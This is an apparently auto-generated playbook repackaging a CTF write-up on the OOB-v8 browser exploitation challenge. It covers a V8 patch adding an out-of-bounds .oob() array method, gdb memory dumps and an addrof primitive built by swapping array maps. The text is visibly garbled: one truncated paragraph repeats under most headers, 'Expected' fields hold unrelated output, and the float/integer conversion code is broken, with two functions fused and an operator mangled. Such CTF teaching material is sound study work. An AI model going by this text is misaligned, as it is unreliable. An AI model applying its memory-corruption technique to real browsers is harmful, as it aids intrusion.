# The Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-445B7E782EAE8D5B`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/browser-exploitation/ctf-2019-oob-v8/the-challenge.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/ctf-2019-oob-v8/the-challenge.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Let's first read the patch itself: In essence, there is a new function ArrayOob that is implemented. We can see it's added to the array object as a .oob() method: There's the odd bit of other stuff thrown around for getting it working, but the actual source of the challenge is (unsurprisingly) ArrayOob itself (with a name like that, who would have thought?). Cleaned up a little, it looks like this: Familiarity with the V8 codebase is unlikely, and even if you _are_ familiar with it, it's unlikely you can read it like a native language. It looks at the number of arguments the function takes, then stores it in len If len is greater than 2, it throws an error (note that the first argument is al

## Concept

Let's first read the patch itself: In essence, there is a new function ArrayOob that is implemented. We can see it's added to the array object as a .oob() method: There's the odd bit of other stuff thrown around for getting it working, but the actual source of the challenge is (unsurprisingly) ArrayOob itself (with a name like that, who would have thought?). Cleaned up a little, it looks like this: Familiarity with the V8 codebase is unlikely, and even if you _are_ familiar with it, it's unlikely you can read it like a native language. It looks at the number of arguments the function takes, then stores it in len If len is greater than 2, it throws an error (note that the first argument is al

## Objective

Reproduce the documented solution for The Challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Patch
- The Patch (command 2)
- The Patch (command 3)
- Integers in V8

## Tools

netcat, python, gdb, file, git

## Phases

### analysis: The Patch

Let's first read the patch itself: In essence, there is a new function ArrayOob that is implemented. We can see it's added to the array object as a .oob() method: There's the odd bit of other stuff thrown around for getting it working, but the actual source of the challenge is (unsurprisingly) ArrayOob itself (with a name like that, who would have thought?). Cleaned up a little, it looks like this: Familiarity with the V8 codebase is unlikely, and even if you _are_ familiar with it, it's unlikel

Documented artifact:
diff --git a/src/bootstrapper.cc b/src/bootstrapper.cc
index b027d36..ef1002f 100644
--- a/src/bootstrapper.cc
+++ b/src/bootstrapper.cc
@@ -1668,6 +1668,8 @@ void Genesis::InitializeGlobal(Handle global_object,
                           Builtins::kArrayPrototypeCopyWithin, 2, false);
     SimpleInstallFunction(isolate_, proto, "fill",
                           Builtins::kArrayPrototypeFill, 1, false);
+    SimpleInstallFunction(isolate_, proto, "oob",
+                          Builtins::kArrayOob,2,false);
     SimpleInstallFunction(isolate_, proto, "find",
                           Builtins::kArrayPrototypeFind, 1, false);
     SimpleInstallFunction(isolate_, proto, "findIndex",
diff --git a/src/builtins/builtins-array.cc b/src/builtins/builtins-array.cc
index 8df340e..9b828ab 100644
--- a/src/builtins/builtins-array.cc
+++ b/src/builtins/builtins-array.cc
@@ -361,6 +361,27 @@ V8_WARN_UNUSED_RESULT Object GenericArrayPush(Isolate* isolate,
   return *final_

### analysis: The Patch (command 2)

Let's first read the patch itself: In essence, there is a new function ArrayOob that is implemented. We can see it's added to the array object as a .oob() method: There's the odd bit of other stuff thrown around for getting it working, but the actual source of the challenge is (unsurprisingly) ArrayOob itself (with a name like that, who would have thought?). Cleaned up a little, it looks like this: Familiarity with the V8 codebase is unlikely, and even if you _are_ familiar with it, it's unlikel

Documented artifact:
+    SimpleInstallFunction(isolate_, proto, "oob",
+                          Builtins::kArrayOob,2,false);

### analysis: The Patch (command 3)

Let's first read the patch itself: In essence, there is a new function ArrayOob that is implemented. We can see it's added to the array object as a .oob() method: There's the odd bit of other stuff thrown around for getting it working, but the actual source of the challenge is (unsurprisingly) ArrayOob itself (with a name like that, who would have thought?). Cleaned up a little, it looks like this: Familiarity with the V8 codebase is unlikely, and even if you _are_ familiar with it, it's unlikel

```cpp
BUILTIN(ArrayOob){
    uint32_t len = args.length();
    if(len > 2) return ReadOnlyRoots(isolate).undefined_value();
    
    Handle receiver;
    ASSIGN_RETURN_FAILURE_ON_EXCEPTION(
        isolate, receiver, Object::ToObject(isolate, args.receiver())
    );
    
    Handle array = Handle::cast(receiver);
    FixedDoubleArray elements = FixedDoubleArray::cast(array->elements());
    uint32_t length = static_cast(array->length()->Number());
    
    if(len == 1) {
        //read
        return *(isolate->factory()->NewNumber(elements.get_scalar(length)));
    } else {
        //write
        Handle value;
        ASSIGN_RETURN_FAILURE_ON_EXCEPTION(
            isolate, value, Object::ToNumber(isolate, args.at(1))
        );
        elements.set(length,value->Number());
        return ReadOnlyRoots(isolate).undefined_value();
    }
}
```

### analysis: Integers in V8

Any output you get will always be in floating-point form; this is because V8 actually _doesn't have a way to express 64-bit integers normally_. We need a way to convert floating-point outputs to hexadecimal addresses (and vice versa!). To do this, we'll use the standard approach, which is as follows: You'll see these functions in most V8 exploits. They essentially just convert between interpreting data as floating-point form or as integers. We're going to throw this into a javascript file exploi

```javascript
var buf = new ArrayBuffer(8);
var f64_buf = new Float64Array(buf);
var u64_buf = new Uint32Array(buf);

function ftoi(val) { // typeof(val) = float
    f64_buf[0] = val;
    return BigInt(u64_buf[0]) + (BigInt(u64_buf[1]) > 32n);
    return f64_buf[0];
}
```

**Expected:** output you get will always be in floating-point form; this is because V8 actually _doesn't have a way to express 64-bit integers normally_.

### analysis: Integers in V8 (command 2)

Any output you get will always be in floating-point form; this is because V8 actually _doesn't have a way to express 64-bit integers normally_. We need a way to convert floating-point outputs to hexadecimal addresses (and vice versa!). To do this, we'll use the standard approach, which is as follows: You'll see these functions in most V8 exploits. They essentially just convert between interpreting data as floating-point form or as integers. We're going to throw this into a javascript file exploi

```bash
./d8 --shell ./exploit.js
```

**Expected:** output you get will always be in floating-point form; this is because V8 actually _doesn't have a way to express 64-bit integers normally_.

### analysis: What exists after the end of an Array?

Instead of creating our own objects, let's focus specifically on how it works for arrays, as that is what we are dealing with here. That is a lot of information. Let's sift through the relevant parts. Firstly, we notice that a is a type JSArray, stored in memory at 0x30b708b4dd70. The array's map is stored at 0x09bccc0c2ed8, with the properties (in this case length) stored at 0x3659bdb00c70. The elements themselves are in a FixedDoubleArray stored at 0x30b708b4dd50. {% hint style="info" %} Remem

```javascript
$ gdb d8 
gef➤  run --allow-natives-syntax
V8 version 7.5.0 (candidate)
d8> a = [1.5, 2.5]
[1.5, 2.5]
d8> %DebugPrint(a)
DebugPrint: 0x30b708b4dd71: [JSArray]
 - map: 0x09bccc0c2ed9  [FastProperties]
 - prototype: 0x2358a3991111 
 - elements: 0x30b708b4dd51  [PACKED_DOUBLE_ELEMENTS]
 - length: 2
 - properties: 0x3659bdb00c71  {
    #length: 0x0418bc0c01a9  (const accessor descriptor)
 }
 - elements: 0x30b708b4dd51  {
           0: 1.5
           1: 2.5
 }
0x9bccc0c2ed9: [Map]
 - type: JS_ARRAY_TYPE
 - instance size: 32
 - inobject properties: 0
 - elements kind: PACKED_DOUBLE_ELEMENTS
 - unused property fields: 0
 - enum length: invalid
 - back pointer: 0x09bccc0c2e89 
 - prototype_validity cell: 0x0418bc0c0609 
 - instance descriptors #1: 0x2358a3991f49 
 - layout descriptor: (nil)
 - transitions #1: 0x2358a3991eb9 Transition array #1:
     0x3659bdb04ba1 : (transition to HOLEY_DOUBLE_ELEMENTS) -> 0x09bccc0c2f29 

 - prototype: 0x2358a3991111 
 - constructor: 0x2358a3990ec1 
 - dependent code: 0x3659bdb002c1 
 - construction counter: 0

[1.5, 2.5]
d8>
```

**Expected:** d8> %DebugPrint(a)
0x2d83ee78e0b9 
[1.5, 2.5]
d8> ^C
gef➤  x/4gx 0x2d83ee78e0b8
0x2d83ee78e0b8:	0x00002a0a9af82ed9	0x00000db811140c71
0x2d83ee78e0c8:	0x00002d83ee78e099	0x0000000200000000

### analysis: What exists after the end of an Array? (command 2)

Instead of creating our own objects, let's focus specifically on how it works for arrays, as that is what we are dealing with here. That is a lot of information. Let's sift through the relevant parts. Firstly, we notice that a is a type JSArray, stored in memory at 0x30b708b4dd70. The array's map is stored at 0x09bccc0c2ed8, with the properties (in this case length) stored at 0x3659bdb00c70. The elements themselves are in a FixedDoubleArray stored at 0x30b708b4dd50. {% hint style="info" %} Remem

```javascript
gef➤  x/4gx 0x30b708b4dd70
0x30b708b4dd70:	0x000009bccc0c2ed9	0x00003659bdb00c71
0x30b708b4dd80:	0x000030b708b4dd51	0x0000000200000000
```

**Expected:** d8> %DebugPrint(a)
0x2d83ee78e0b9 
[1.5, 2.5]
d8> ^C
gef➤  x/4gx 0x2d83ee78e0b8
0x2d83ee78e0b8:	0x00002a0a9af82ed9	0x00000db811140c71
0x2d83ee78e0c8:	0x00002d83ee78e099	0x0000000200000000

### analysis: What exists after the end of an Array? (command 3)

Instead of creating our own objects, let's focus specifically on how it works for arrays, as that is what we are dealing with here. That is a lot of information. Let's sift through the relevant parts. Firstly, we notice that a is a type JSArray, stored in memory at 0x30b708b4dd70. The array's map is stored at 0x09bccc0c2ed8, with the properties (in this case length) stored at 0x3659bdb00c70. The elements themselves are in a FixedDoubleArray stored at 0x30b708b4dd50. {% hint style="info" %} Remem

```javascript
gef➤  x/10gx 0x000030b708b4dd50
0x30b708b4dd50:	0x00003659bdb014f9	0x0000000200000000  <- elements (map, length)
0x30b708b4dd60:	0x3ff8000000000000	0x4004000000000000  <- array entries
0x30b708b4dd70:	0x000009bccc0c2ed9	0x00003659bdb00c71  <- JSArray
0x30b708b4dd80:	0x000030b708b4dd51	0x0000000200000000
0x30b708b4dd90:	0x00003659bdb01cc9	0x0000000400000000
```

**Expected:** d8> %DebugPrint(a)
0x2d83ee78e0b9 
[1.5, 2.5]
d8> ^C
gef➤  x/4gx 0x2d83ee78e0b8
0x2d83ee78e0b8:	0x00002a0a9af82ed9	0x00000db811140c71
0x2d83ee78e0c8:	0x00002d83ee78e099	0x0000000200000000

### analysis: Values vs Pointers

The important thing to note is that sometimes a program will store values (pass by value), and sometimes it will store a pointer to a value (pass by reference). We can abuse this functionality, because an array of doubles will store the double values themselves while an array of objects will store pointers to the objects. This means there is an extra link in the chain - if we do array[2] on an array of doubles, V8 will go to the address in memory, read the value there, and return it. If we do ar

```javascript
var float_arr = [1.5, 2.5]
var obj1 = {a: 1, b: 2}
var obj2 = {a: 5, b: 10}
var obj_arr = [obj1, obj2]
```

**Expected:** gef➤  run --allow-natives-syntax --shell exploit.js
V8 version 7.5.0 (candidate)
d8> var float_arr = [1.5, 2.5] 
undefined
d8> var obj1 = {a: 1, b: 2}
undefined
d8> var obj2 = {a: 5, b: 10}
undefined
d8> var obj_arr = [obj1, obj2]
undefined
d8> %DebugPrint(float_arr)
0x3a38af88e0c9 
[1.5, 2.5]
d8> %DebugPrint(obj_arr)
0x3a38af8915f1 
[{a: 1, b: 2}, {a: 5, b: 10}]
...
d8> %DebugPrint(obj1)
0x3a38af8904f1 
{a: 1, b: 2}
d8> %DebugPrint(obj2)
0x3a38af8906b1 
{a: 5, b: 10}

### analysis: Values vs Pointers (command 2)

The important thing to note is that sometimes a program will store values (pass by value), and sometimes it will store a pointer to a value (pass by reference). We can abuse this functionality, because an array of doubles will store the double values themselves while an array of objects will store pointers to the objects. This means there is an extra link in the chain - if we do array[2] on an array of doubles, V8 will go to the address in memory, read the value there, and return it. If we do ar

```javascript
gef➤  x/4gx 0x3a38af88e0c8
0x3a38af88e0c8:	0x0000179681882ed9	0x0000389170c80c71
0x3a38af88e0d8:	0x00003a38af88e0a9	0x0000000200000000
gef➤  x/4gx 0x00003a38af88e0a8    <-- access elements array
0x3a38af88e0a8:	0x0000389170c814f9	0x0000000200000000
0x3a38af88e0b8:	0x3ff8000000000000	0x4004000000000000
```

**Expected:** gef➤  run --allow-natives-syntax --shell exploit.js
V8 version 7.5.0 (candidate)
d8> var float_arr = [1.5, 2.5] 
undefined
d8> var obj1 = {a: 1, b: 2}
undefined
d8> var obj2 = {a: 5, b: 10}
undefined
d8> var obj_arr = [obj1, obj2]
undefined
d8> %DebugPrint(float_arr)
0x3a38af88e0c9 
[1.5, 2.5]
d8> %DebugPrint(obj_arr)
0x3a38af8915f1 
[{a: 1, b: 2}, {a: 5, b: 10}]
...
d8> %DebugPrint(obj1)
0x3a38af8904f1 
{a: 1, b: 2}
d8> %DebugPrint(obj2)
0x3a38af8906b1 
{a: 5, b: 10}

### analysis: Values vs Pointers (command 3)

The important thing to note is that sometimes a program will store values (pass by value), and sometimes it will store a pointer to a value (pass by reference). We can abuse this functionality, because an array of doubles will store the double values themselves while an array of objects will store pointers to the objects. This means there is an extra link in the chain - if we do array[2] on an array of doubles, V8 will go to the address in memory, read the value there, and return it. If we do ar

```javascript
gef➤  x/4gx 0x3a38af8915f0
0x3a38af8915f0:	0x0000179681882f79	0x0000389170c80c71
0x3a38af891600:	0x00003a38af8915d1	0x0000000200000000
gef➤  x/4gx 0x00003a38af8915d0    <-- access elements array
0x3a38af8915d0:	0x0000389170c80801	0x0000000200000000
0x3a38af8915e0:	0x00003a38af8904f1	0x00003a38af8906b1
```

**Expected:** gef➤  run --allow-natives-syntax --shell exploit.js
V8 version 7.5.0 (candidate)
d8> var float_arr = [1.5, 2.5] 
undefined
d8> var obj1 = {a: 1, b: 2}
undefined
d8> var obj2 = {a: 5, b: 10}
undefined
d8> var obj_arr = [obj1, obj2]
undefined
d8> %DebugPrint(float_arr)
0x3a38af88e0c9 
[1.5, 2.5]
d8> %DebugPrint(obj_arr)
0x3a38af8915f1 
[{a: 1, b: 2}, {a: 5, b: 10}]
...
d8> %DebugPrint(obj1)
0x3a38af8904f1 
{a: 1, b: 2}
d8> %DebugPrint(obj2)
0x3a38af8906b1 
{a: 5, b: 10}

### analysis: Leaking Object Addresses

What happens if we overwrite the map of an object array with the map of a float array? Logic dictates that it would treat it as a double rather than a pointer, resulting in a leak of the location of obj1! Let's try it. We leak 0x3a38af8904f1 - which is indeed the location of obj1! We therefore can leak the location of objects. We call this an addrof primitive, and we can add another function to our exploit.js to simplify it: {% hint style="warning" %} Really importantly, the reason we can set ma

```javascript
d8> var map_float = float_arr.oob()
d8> obj_arr.oob(map_float)
d8> ftoi(obj_arr[0]).toString(16)
"3a38af8904f1"
```

**Expected:** return the value as a double, which we noted before! If it returned that object itself, the program would crash.

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/browser-exploitation/ctf-2019-oob-v8/the-challenge.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/ctf-2019-oob-v8/the-challenge.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
